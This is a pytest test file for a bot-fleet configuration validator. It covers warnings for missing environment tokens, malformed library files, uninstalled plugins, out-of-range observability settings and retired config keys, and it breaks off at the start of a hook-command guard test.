"""Tests for validator.py — validate() with missing env vars and library refs."""

from __future__ import annotations

import json
import os
import re
from pathlib import Path

import pytest

from claudlobby import validator as validator_module
from claudlobby.config import load_fleet
from claudlobby.github_login import APP, COMPUTER, Login
from claudlobby.known_values import _AUTO_ELIGIBLE_RENAMES
from tests.package_fixtures import source_package
from tests.test_plugin_update_scope import REGISTRIES, registry_text
from claudlobby.paths import Paths
from claudlobby.validator import _grant_wellformed, validate

REPO = Path(__file__).resolve().parent.parent


def _make_paths(root: Path) -> Paths:
    return Paths(root=root, fleet_dir=None, package=source_package())


def _ignition_warnings(report) -> list[str]:
    return [w for w in report.warnings if "ignition door is armed" in w]


def _goal_binding_warnings(report) -> list[str]:
    return [w for w in report.warnings if "check-in-equipped" in w]


def _arm_briefing(text: str) -> str:
    """Give the fixture's `lead` a briefing slot — one armed ignition door."""
    armed = text.replace(
        "    lead:\n      expertise: [orchestration]\n",
        "    lead:\n      expertise: [orchestration]\n"
        "      briefing:\n"
        "        slots:\n"
        '          morning: "*-*-* 08:30:00"\n',
    )
    assert armed != text, "replace() no-opped — the fixture's indentation moved"
    return armed


def _validate_with_real_resolver(
    fleet_dir, monkeypatch, *, env_text: str = "TASK_RECHECK_ENABLED=0\n"
):
    """`validate()` with the repo's REAL `claudlobby/_runtime_scripts/` wired (#1633/#1680).

    task-recheck ships opt-out, so a resolver-unavailable fallback reads it as
    ARMED and every disarmed ignition case collapses to silence; the `.env`
    then disarms it so "no door armed" is reachable at all. Returns
    ``(report, fleet)``.
    """
    monkeypatch.setenv("GITHUB_PAT", "ghp_test")
    monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
    monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
    # Wire whatever is MISSING rather than keying on the directory's existence
    # (origin/main's fix for the same #1588 class, adopted here). `fleet_dir`
    # now ships a real `mcp-package-grammar.py`, so `claudlobby/_runtime_scripts/` EXISTS without being
    # wired, and an existence check skips the wiring silently: the switch
    # resolver then cannot read its doors, `task-recheck` falls back to ARMED
    # regardless of `.env`, and `_validate_ignition`'s early return makes every
    # scenario below pass vacuously.
    #
    # Per-entry links, never a whole-dir symlink: fixtures delete files under
    # `claudlobby/_runtime_scripts/`, and through a directory symlink those unlinks reach the repo's
    # own copies.
    lib = fleet_dir / "lib"
    lib.mkdir(exist_ok=True)
    for real in (REPO / "claudlobby/_runtime_scripts").iterdir():
        link = lib / real.name
        if not link.exists():
            link.symlink_to(real)
    # Repairing is not the same as having repaired: assert the wiring is LIVE
    # (#1689). Testing for the FILE the resolver needs tests the proposition;
    # testing that a directory exists is the proxy that failed (#1588).
    assert (lib / "env-tiers.sh").is_file(), (
        f"{lib} exists but does not carry the real claudlobby/_runtime_scripts/ — the switch resolver "
        f"cannot run, so TASK_RECHECK_ENABLED=0 never lands and task-recheck "
        f"reads ARMED. Every disarmed case here would measure the wrong state."
    )
    (fleet_dir / ".env").write_text(env_text)
    fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
    return validate(fleet, _make_paths(fleet_dir)), fleet


def _with_fleet_key(text: str, block: str) -> str:
    """Insert a fleet-level mapping key into the shared fixture manifest.

    Anchored on `  teams:` rather than appended after `    model: opus`, which
    is the idiom this file used to carry: inserting there puts the new key
    BETWEEN `defaults:` and its own `guardrails:`/`protocols:` entries, so
    YAML re-parents them onto the new key and `defaults` silently loses them
    (measured: `defaults -> {'model': 'opus'}`,
    `system_defaults -> {'enabled': False, 'guardrails': [...], 'protocols': [...]}`).
    """
    anchor = "  teams:\n"
    assert text.count(anchor) == 1, "the fixture manifest's teams: block moved"
    return text.replace(anchor, block + anchor)


class TestValidate:
    def test_valid_fleet_no_errors(self, fleet_dir, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test123")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert not report.has_errors

    def test_codex_agent_cli_is_refused_until_the_adapter_ships(self, fleet_dir, monkeypatch):
        """#2145 F11: `codex` parses (the vocabulary ships) but is an error, so
        `config plan` refuses it, until the execution adapter (#2149) lands."""
        monkeypatch.setenv("GITHUB_PAT", "ghp_test123")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        manifest = fleet_dir / "fleet.yaml"
        base = manifest.read_text()
        anchor = "    worker-1:\n      expertise: [software-engineering]\n"
        assert anchor in base, "the fixture's worker-1 stanza moved"
        paths = _make_paths(fleet_dir)

        manifest.write_text(base.replace(anchor, anchor + "      agent_cli: codex\n"))
        report = validate(load_fleet(manifest)[0], paths)
        refused = [e for e in report.errors if "execution adapter not shipped" in e]
        assert report.has_errors
        assert len(refused) == 1 and "'worker-1'" in refused[0], report.errors

        manifest.write_text(base.replace(anchor, anchor + "      agent_cli: claude\n"))
        report = validate(load_fleet(manifest)[0], paths)
        assert not report.has_errors, report.errors

    def test_a_leftover_runtime_key_never_quietly_runs_another_cli(self, fleet_dir, monkeypatch):
        """#2145 Q1: `runtime:` is the draft spelling of `agent_cli:`; nothing reads
        it. A value naming a CLI the bot will not run is refused (it would otherwise
        run claude in silence); `runtime: claude` changes nothing and only warns."""
        monkeypatch.setenv("GITHUB_PAT", "ghp_test123")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        manifest = fleet_dir / "fleet.yaml"
        base = manifest.read_text()
        anchor = "    worker-1:\n      expertise: [software-engineering]\n"
        defaults = "    protocols: [report-back]\n"
        assert anchor in base and base.count(defaults) == 1, "the fixture moved"
        paths = _make_paths(fleet_dir)

        manifest.write_text(base.replace(anchor, anchor + "      runtime: codex\n"))
        report = validate(load_fleet(manifest)[0], paths)
        refused = [e for e in report.errors if "runtime" in e]
        assert refused == ["bot 'worker-1': runtime is 'codex', but nothing reads it — the key is agent_cli:, "
                           "so this would run 'claude'. Rename it to agent_cli: (#2145)."], report.errors

        manifest.write_text(base.replace(defaults, defaults + "    runtime: codex\n"))
        report = validate(load_fleet(manifest)[0], paths)
        refused = [e for e in report.errors if "runtime" in e]
        assert refused == ["defaults.runtime is 'codex', but nothing reads it — the key is agent_cli:, "
                           "so this would run 'claude'. Rename it to agent_cli: (#2145)."], report.errors

        manifest.write_text(base.replace(anchor, anchor + "      runtime: claude\n"))
        report = validate(load_fleet(manifest)[0], paths)
        assert not report.has_errors, report.errors
        assert ("retired-key", "bot 'worker-1': runtime has no reader — the key is agent_cli: (#2145); "
                "rename or remove it") in report.categorized()

    def test_missing_expertise_is_error(self, fleet_dir, monkeypatch):
        # Overwrite fleet.yaml with a bot referencing nonexistent expertise
        yaml_text = (fleet_dir / "fleet.yaml").read_text()
        yaml_text = yaml_text.replace("orchestration", "nonexistent-role")
        (fleet_dir / "fleet.yaml").write_text(yaml_text)

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert report.has_errors
        assert any("nonexistent-role" in e for e in report.errors)

    def test_malformed_library_frontmatter_is_error(self, fleet_dir, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test123")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        bad = fleet_dir / "library" / "guardrails" / "bad-frontmatter.md"
        bad.parent.mkdir(parents=True, exist_ok=True)
        # description value opens with a backtick — a YAML reserved indicator (#791)
        bad.write_text("---\ndescription: `x` is bad yaml\n---\n\nBody.\n")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert report.has_errors
        assert any(
            "malformed frontmatter" in e and "bad-frontmatter.md" in e
            for e in report.errors
        )

    def test_missing_env_var_is_warning(self, fleet_dir, monkeypatch):
        # Ensure GITHUB_PAT is NOT set
        monkeypatch.delenv("GITHUB_PAT", raising=False)
        monkeypatch.delenv("TELEGRAM_TOKEN_LEAD", raising=False)
        monkeypatch.delenv("TELEGRAM_TOKEN_WORKER1", raising=False)

        # Give the lead bot the github MCP so it needs GITHUB_PAT
        yaml_text = (fleet_dir / "fleet.yaml").read_text()
        yaml_text = yaml_text.replace(
            "expertise: [orchestration]",
            "expertise: [orchestration]\n      mcp: [github]",
        )
        (fleet_dir / "fleet.yaml").write_text(yaml_text)

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("GITHUB_PAT" in w for w in report.warnings)

    def test_empty_mcp_env_var_is_warning(self, fleet_dir, monkeypatch):
        # Value-based (#755): an MCP contract var scaffolded as an empty stub
        # (present but "") must still warn — MCP vars ARE auto-scaffolded, so a
        # presence check goes permanently silent after the first cold generate.
        monkeypatch.setenv("GITHUB_PAT", "")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        yaml_text = (fleet_dir / "fleet.yaml").read_text()
        yaml_text = yaml_text.replace(
            "expertise: [orchestration]",
            "expertise: [orchestration]\n      mcp: [github]",
        )
        (fleet_dir / "fleet.yaml").write_text(yaml_text)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("GITHUB_PAT" in w for w in report.warnings)

    def test_a_guide_without_a_server_keeps_the_contract_of_another_connectors_guide(
        self, fleet_dir, monkeypatch
    ):
        # Both lists of a file from before `connectors:` count, so validate
        # checks the env contract of the guide beside the bot's server. Only
        # that guide declares the var here.
        monkeypatch.delenv("SPROCKET_API_KEY", raising=False)
        library = fleet_dir / "library"
        (library / "mcp" / "sprocket.json").write_text(
            json.dumps({"sprocket": {"command": "sprocket-mcp", "args": []}})
        )
        (library / "integrations" / "sprocket.md").write_text(
            "---\ntitle: Sprocket\nenv_contract:\n  SPROCKET_API_KEY:\n"
            "    description: Sprocket API key\n    default_tier: bot\n"
            "    secret: true\n---\n\n# Sprocket\n\nUse the sprocket server.\n"
        )
        (library / "integrations" / "gadget.md").write_text(
            "---\ntitle: Gadget\n---\n\n# Gadget\n\nUse the gadget CLI.\n"
        )
        yaml_text = (fleet_dir / "fleet.yaml").read_text()
        yaml_text = yaml_text.replace(
            "expertise: [orchestration]",
            "expertise: [orchestration]\n      mcp: [sprocket]\n      integrations: [gadget]",
        )
        (fleet_dir / "fleet.yaml").write_text(yaml_text)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        report = validate(fleet, _make_paths(fleet_dir))
        assert any(
            "integration/sprocket" in w and "SPROCKET_API_KEY" in w
            for w in report.warnings
        ), report.warnings

    def test_env_has_value_is_value_based(self):
        # The shared predicate behind all three "requires VAR but it's not set"
        # warnings (MCP / tool / token_env): absent AND empty both count as
        # unset; a real value (even "0") counts as set (#755).
        ev = validator_module._env_has_value
        assert ev({}, "X") is False
        assert ev({"X": ""}, "X") is False
        assert ev({"X": "v"}, "X") is True
        assert ev({"X": "0"}, "X") is True

    def test_empty_tool_env_var_is_warning(self, fleet_dir, monkeypatch):
        # #755 helper backs the tool env-contract warning too (validator.py:378).
        # A tool declaring `env: [TOOLTOKEN]` with the var present-but-empty warns.
        from textwrap import dedent

        from claudlobby.config import ToolEntry

        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        monkeypatch.setenv("TOOLTOKEN", "")
        tool_dir = fleet_dir / "library" / "tools" / "envtool"
        tool_dir.mkdir(parents=True)
        (tool_dir / "tool.yaml").write_text(
            dedent(
                """\
                type: script
                env: [TOOLTOKEN]
                """
            )
        )
        (tool_dir / "envtool.py.j2").write_text("X = 1\n")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].tools = [ToolEntry(name="envtool")]
        report = validate(fleet, _make_paths(fleet_dir))
        assert any("TOOLTOKEN" in w for w in report.warnings)

    def test_missing_telegram_token_is_warning(self, fleet_dir, monkeypatch):
        monkeypatch.delenv("TELEGRAM_TOKEN_LEAD", raising=False)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("TELEGRAM_TOKEN_LEAD" in w for w in report.warnings)

    def test_empty_telegram_token_is_warning(self, fleet_dir, monkeypatch):
        # Value-based, not presence-based (#755): a scaffolded-but-empty token_env
        # (key present, value "") must still warn — else the nudge fires once then
        # goes permanently silent even though the operator never filled it in.
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "")
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("TELEGRAM_TOKEN_LEAD" in w for w in report.warnings)

    def test_unreadable_integration_skips_with_warning(self, fleet_dir, caplog):
        # Give lead bot an explicit integration so validator walks it
        yaml_text = (fleet_dir / "fleet.yaml").read_text()
        yaml_text = yaml_text.replace(
            "expertise: [orchestration]",
            "expertise: [orchestration]\n      integrations: [github]",
        )
        (fleet_dir / "fleet.yaml").write_text(yaml_text)

        # Make the integration file unreadable
        int_file = fleet_dir / "library" / "integrations" / "github.md"
        int_file.chmod(0o000)

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        # Must not crash — OSError is caught
        report = validate(fleet, paths)
        assert not report.has_errors

        # Restore permissions for cleanup
        int_file.chmod(0o644)

        # Verify the warning was emitted via logging
        assert "skipping" in caplog.text

    def test_empty_bots_is_rejected_while_loading(self, fleet_dir):
        (fleet_dir / "fleet.yaml").write_text(
            "fleet:\n  name: empty\n  manager: lead\n  bots: {}\n"
        )
        with pytest.raises(ValueError, match=r"fleet.manager.*not in fleet.bots"):
            load_fleet(fleet_dir / "fleet.yaml")

    def test_reports_to_invalid_ref_is_warning(self, fleet_dir, monkeypatch):
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        yaml_text = (fleet_dir / "fleet.yaml").read_text()
        yaml_text = yaml_text.replace(
            "expertise: [software-engineering]",
            "expertise: [software-engineering]\n      reports_to: nonexistent-bot",
        )
        (fleet_dir / "fleet.yaml").write_text(yaml_text)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any(
            "reports_to" in w and "nonexistent-bot" in w for w in report.warnings
        )

    def test_manages_invalid_ref_is_warning(self, fleet_dir, monkeypatch):
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        yaml_text = (fleet_dir / "fleet.yaml").read_text()
        yaml_text = yaml_text.replace(
            "expertise: [orchestration]",
            "expertise: [orchestration]\n      manages: [worker-1, ghost-bot]",
        )
        (fleet_dir / "fleet.yaml").write_text(yaml_text)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("manages" in w and "ghost-bot" in w for w in report.warnings)
        # worker-1 exists, so no warning for it
        assert not any("manages" in w and "worker-1" in w for w in report.warnings)

    def test_tools_deny_conflicts_with_expertise(self, fleet_dir, monkeypatch):
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        yaml_text = (fleet_dir / "fleet.yaml").read_text()
        yaml_text = yaml_text.replace(
            "expertise: [software-engineering]",
            "expertise: [software-engineering]\n      tool_permissions:\n        deny: [Write, Edit]",
        )
        (fleet_dir / "fleet.yaml").write_text(yaml_text)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any(
            "tools.deny" in w and "software-engineering" in w for w in report.warnings
        )

    def test_tools_deny_no_conflict_for_reviewer(self, fleet_dir, monkeypatch):
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        monkeypatch.setenv("GITHUB_PAT", "ghp_test123")
        # Add code-review expertise file
        (fleet_dir / "library" / "expertise" / "code-review.md").write_text(
            "# Reviewer\n\nReview PRs.\n"
        )
        yaml_text = (fleet_dir / "fleet.yaml").read_text()
        yaml_text = yaml_text.replace(
            "expertise: [software-engineering]",
            "expertise: [code-review]\n      tool_permissions:\n        deny: [Write, Edit]",
        )
        (fleet_dir / "fleet.yaml").write_text(yaml_text)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        # code-review has no core tools that conflict with Write/Edit deny
        assert not any("tools.deny" in w for w in report.warnings)

    def test_tools_allow_deny_overlap_warns(self, fleet_dir, monkeypatch):
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")
        yaml_text = (fleet_dir / "fleet.yaml").read_text()
        yaml_text = yaml_text.replace(
            "expertise: [software-engineering]",
            "expertise: [software-engineering]\n      tool_permissions:\n        deny: [Write]\n        allow: [Write, Read]",
        )
        (fleet_dir / "fleet.yaml").write_text(yaml_text)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("both allow and deny" in w for w in report.warnings)


def test_a_fleet_that_still_lists_the_removed_review_protocol_is_told_the_command(fleet_dir, monkeypatch):
    """A warning, and its bots still compose (#2188)."""
    from claudlobby.composer import compose_claude_md
    yaml = fleet_dir / "fleet.yaml"
    before = _validate_with_real_resolver(fleet_dir, monkeypatch)[0]
    yaml.write_text(yaml.read_text().replace(
        "expertise: [software-engineering]", "expertise: [software-engineering]\n      protocols: [same-identity-fallback]"))
    fleet, paths = load_fleet(yaml)[0], _make_paths(fleet_dir)
    report = validate(fleet, paths)
    [said] = [w for w in report.warnings if "same-identity-fallback" in w]
    assert "section will be skipped" in said and "`claudlobby task review`" in said
    assert report.errors == before.errors
    assert "Build things." in compose_claude_md(fleet.bots["worker-1"], fleet, paths)


class TestPluginValidation:
    """_validate_fleet warns about missing plugins and validates format."""

    def _env_patch(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")

    def _fake_installed(self, tmp_path, monkeypatch, plugins_dict):
        import json

        fake_home = tmp_path / "fakehome"
        plugins_dir = fake_home / ".claude" / "plugins"
        plugins_dir.mkdir(parents=True)
        (plugins_dir / "installed_plugins.json").write_text(
            json.dumps({"plugins": plugins_dict})
        )
        monkeypatch.setenv("HOME", str(fake_home))

    def test_defaults_validated_even_without_plugins_section(
        self, fleet_dir, monkeypatch, tmp_path
    ):
        """No plugins: section in yaml → defaults still apply and get validated."""
        self._env_patch(monkeypatch)
        self._fake_installed(
            tmp_path, monkeypatch, {"claudna@Claudfather": [{"scope": "user"}]}
        )
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        # Default plugins present but installed → no warnings about missing
        assert not any(
            "claudna@Claudfather" in w and "not installed" in w for w in report.warnings
        )

    def test_include_defaults_false_no_plugin_warnings(
        self, fleet_dir, monkeypatch, tmp_path
    ):
        """include_defaults: false + no additional → no install warnings, but does warn about disabling."""
        self._env_patch(monkeypatch)
        fake_home = tmp_path / "fakehome"
        fake_home.mkdir()
        monkeypatch.setenv("HOME", str(fake_home))
        from claudlobby.config import PluginsConfig

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.plugins = PluginsConfig(required=[], include_defaults=False)
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("include_defaults is false" in w for w in report.warnings)
        assert not any("not installed" in w for w in report.warnings)

    def test_validate_warns_missing_manifest(self, fleet_dir, monkeypatch, tmp_path):
        """Plugins declared but installed_plugins.json doesn't exist."""
        self._env_patch(monkeypatch)
        fake_home = tmp_path / "fakehome"
        fake_home.mkdir()
        monkeypatch.setenv("HOME", str(fake_home))
        from claudlobby.config import PluginsConfig

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.plugins = PluginsConfig(required=["claudna@Claudfather"])
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("installed_plugins.json" in w for w in report.warnings)

    def test_validate_warns_missing_plugin(self, fleet_dir, monkeypatch, tmp_path):
        """Plugin declared but not in installed_plugins.json."""
        self._env_patch(monkeypatch)
        self._fake_installed(
            tmp_path, monkeypatch, {"telegram@claude-plugins-official": [{"scope": "user"}]}
        )
        from claudlobby.config import PluginsConfig

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.plugins = PluginsConfig(
            required=["claudna@Claudfather", "telegram@claude-plugins-official"]
        )
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any(
            "claudna@Claudfather" in w and "not installed" in w for w in report.warnings
        )
        assert not any(
            "telegram@claude-plugins-official" in w and "not installed" in w
            for w in report.warnings
        )

    def test_validate_no_warn_installed_plugin(self, fleet_dir, monkeypatch, tmp_path):
        """Plugin declared and present in installed_plugins.json → no warning."""
        self._env_patch(monkeypatch)
        self._fake_installed(
            tmp_path, monkeypatch, {"claudna@Claudfather": [{"scope": "user"}]}
        )
        from claudlobby.config import PluginsConfig

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.plugins = PluginsConfig(required=["claudna@Claudfather"])
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert not any(
            "claudna@Claudfather" in w and "not installed" in w for w in report.warnings
        )

    @pytest.mark.parametrize("case", sorted(REGISTRIES))
    def test_a_plugin_counts_as_installed_as_a_bots_start_counts_it(
        self, fleet_dir, monkeypatch, tmp_path, case
    ):
        """The same registries, the same answer as plugin_ensure's (#3303)."""
        from claudlobby.config import PluginsConfig

        self._env_patch(monkeypatch)
        self._fake_installed(tmp_path, monkeypatch, {})
        registry = tmp_path / "fakehome/.claude/plugins/installed_plugins.json"
        registry.write_text(registry_text(case, tmp_path / "bot"))
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.plugins = PluginsConfig(required=["claudna@Claudfather"])
        report = validate(fleet, _make_paths(fleet_dir))
        kinds = [kind for kind, _ in report.categorized() if kind.startswith("plugin-")]
        assert kinds == [kind for kind in [REGISTRIES[case][2]] if kind]

    def test_validate_warns_bad_plugin_format(self, fleet_dir, monkeypatch, tmp_path):
        """Plugin name not matching name@marketplace gets a warning."""
        self._env_patch(monkeypatch)
        self._fake_installed(tmp_path, monkeypatch, {})
        from claudlobby.config import PluginsConfig

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.plugins = PluginsConfig(required=["bad-no-at-sign"])
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("name@marketplace format" in w for w in report.warnings)

    def test_validate_warns_bad_marketplace_repo(
        self, fleet_dir, monkeypatch, tmp_path
    ):
        """Marketplace repo not matching org/repo gets a warning."""
        self._env_patch(monkeypatch)
        self._fake_installed(tmp_path, monkeypatch, {})
        from claudlobby.config import PluginsConfig

        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.plugins = PluginsConfig(
            required=[],
            marketplaces={
                "Bad": {"source": {"source": "github", "repo": "noslash"}},
            },
        )
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any("<org>/<repo> format" in w for w in report.warnings)


class TestObservabilityValidation:
    """Observability config range validation."""

    def _env_patch(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")

    def test_default_observability_no_warnings(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert not any("observability" in w for w in report.warnings)

    def test_pulse_interval_zero_warns(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].observability.pulse_interval = 0
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any(
            "pulse_interval must be > 0" in w and "lead" in w for w in report.warnings
        )

    def test_pulse_interval_over_3600_warns(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["worker-1"].observability.pulse_interval = 7200
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any(
            "pulse_interval > 3600" in w and "worker-1" in w for w in report.warnings
        )

    def test_a_retired_cutover_flag_in_the_fleet_tier_is_disclosed_not_ignored(self, fleet_dir, monkeypatch):
        """A fleet `.env` tier that still carries `PLANE_READ_*` / `PLANE_LEGACY_WRITE_*`
        (the estate's state on the R3 deploy day) loads and composes clean — and
        validate SAYS the line is dead, the shape `reap_days` gets (F18 closure, R3)."""
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        paths.env_file.write_text("PLANE_READ_OPEN=1\nPLANE_LEGACY_WRITE_REPORT=0\nGITHUB_PAT=ghp_x\n")
        report = validate(fleet, paths)
        flagged = [w for w in report.warnings if "retired cutover" in w]
        assert any("PLANE_READ_OPEN" in w for w in flagged) and any("PLANE_LEGACY_WRITE_REPORT" in w for w in flagged)
        assert not any("GITHUB_PAT" in w for w in report.warnings)
        assert not report.errors

    def test_every_dead_flag_warns_not_just_the_two_prefixes(self, fleet_dir, monkeypatch):
        """Chunk N: the sweep is DERIVED from the switch registry, so a flag
        stops being warned about the moment a door stops reading it — nobody
        has to remember to add a row.

        Three tiers, and each carries different knowledge: a RETIRED name says
        what it used to do (PLANE_SHADOW_ENABLED — the shadow was deleted in
        F18 R2a and the Mini's engineering .env still carried it, which is the
        live case this closes); an unknown flag in one of OUR namespaces says
        no shipped door reads it; and a live switch, or a fleet's OWN tooling
        variable, says nothing at all. That last one is load-bearing: warning
        about MYTOOL_ENABLED would teach operators to skim the check, which
        costs more than the flag it caught."""
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        paths = _make_paths(fleet_dir)
        paths.env_file.write_text(
            "PLANE_SHADOW_ENABLED=1\n"      # retired by name
            "PLANE_WIDGET_ENABLED=1\n"      # our namespace, no door
            "TASK_RECHECK_ENABLED=0\n"      # a LIVE switch, turned off
            "MYTOOL_ENABLED=1\n"            # not ours
        )
        report = validate(fleet, paths)
        dead = [w for w in report.warnings if "DEAD flag" in w]
        assert any("PLANE_SHADOW_ENABLED" in w and "shadow was deleted" in w
                   for w in dead)
        assert any("PLANE_WIDGET_ENABLED" in w for w in dead)
        assert not any("TASK_RECHECK_ENABLED" in w for w in report.warnings)
        assert not any("MYTOOL_ENABLED" in w for w in report.warnings)
        assert not report.errors

    def test_a_retired_observability_key_is_disclosed_not_ignored(self, fleet_dir, monkeypatch):
        """`observability.reap_days` has no reader since the F18 closure
        (#1467): a manifest that still sets it loads, and validate SAYS so,
        naming the key — a config field nothing reads must not be swallowed
        (test_reap_days_zero_warns / test_reap_days_over_365_warns went with the
        knob: there is no range to check on a key nothing reads)."""
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["lead"].observability.retired = ("reap_days",)
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any(
            "observability.reap_days has no reader since the F18 closure" in w and "lead" in w
            for w in report.warnings
        )
        assert not any("reap_days" in w and "worker-1" in w for w in report.warnings)

    def test_bridge_heal_max_attempts_out_of_range_warns(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["worker-1"].observability.bridge_heal_max_attempts = 11
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert any(
            "bridge_heal_max_attempts" in w and "worker-1" in w for w in report.warnings
        )

    def test_bridge_heal_valid_no_warn(self, fleet_dir, monkeypatch):
        self._env_patch(monkeypatch)
        fleet, _md = load_fleet(fleet_dir / "fleet.yaml")
        fleet.bots["worker-1"].observability.bridge_heal = True
        fleet.bots["worker-1"].observability.bridge_heal_max_attempts = 3
        paths = _make_paths(fleet_dir)
        report = validate(fleet, paths)
        assert not any("bridge_heal" in w for w in report.warnings)


class TestHookCommandSourceGuard:
    """Absolute hook commands under the #702 L1 source guard.

    The old soft existence check (warn when an absolute command file is missing)
    is dropped — provenance replaces existence (G14). An absolute hook command is
    now a hard error whether or not the file exists; it must anchor on a composer
    path or be declared. hooks[].command is a word-split field, so an embedded
    absolute is caught too.
    """

    def _env_patch(self, monkeypatch):
        monkeypatch.setenv("GITHUB_PAT", "ghp_test")
        monkeypatch.setenv("TELEGRAM_TOKEN_LEAD", "123:abc")
        monkeypatch.setenv("TELEGRAM_TOKEN_WORKER1", "456:def")

    def test_absolute_command_errors_and_existence_check_is_gone(
        self, fleet_dir, monkeypatch
    ):
        self._env_patch(monkeypatch)
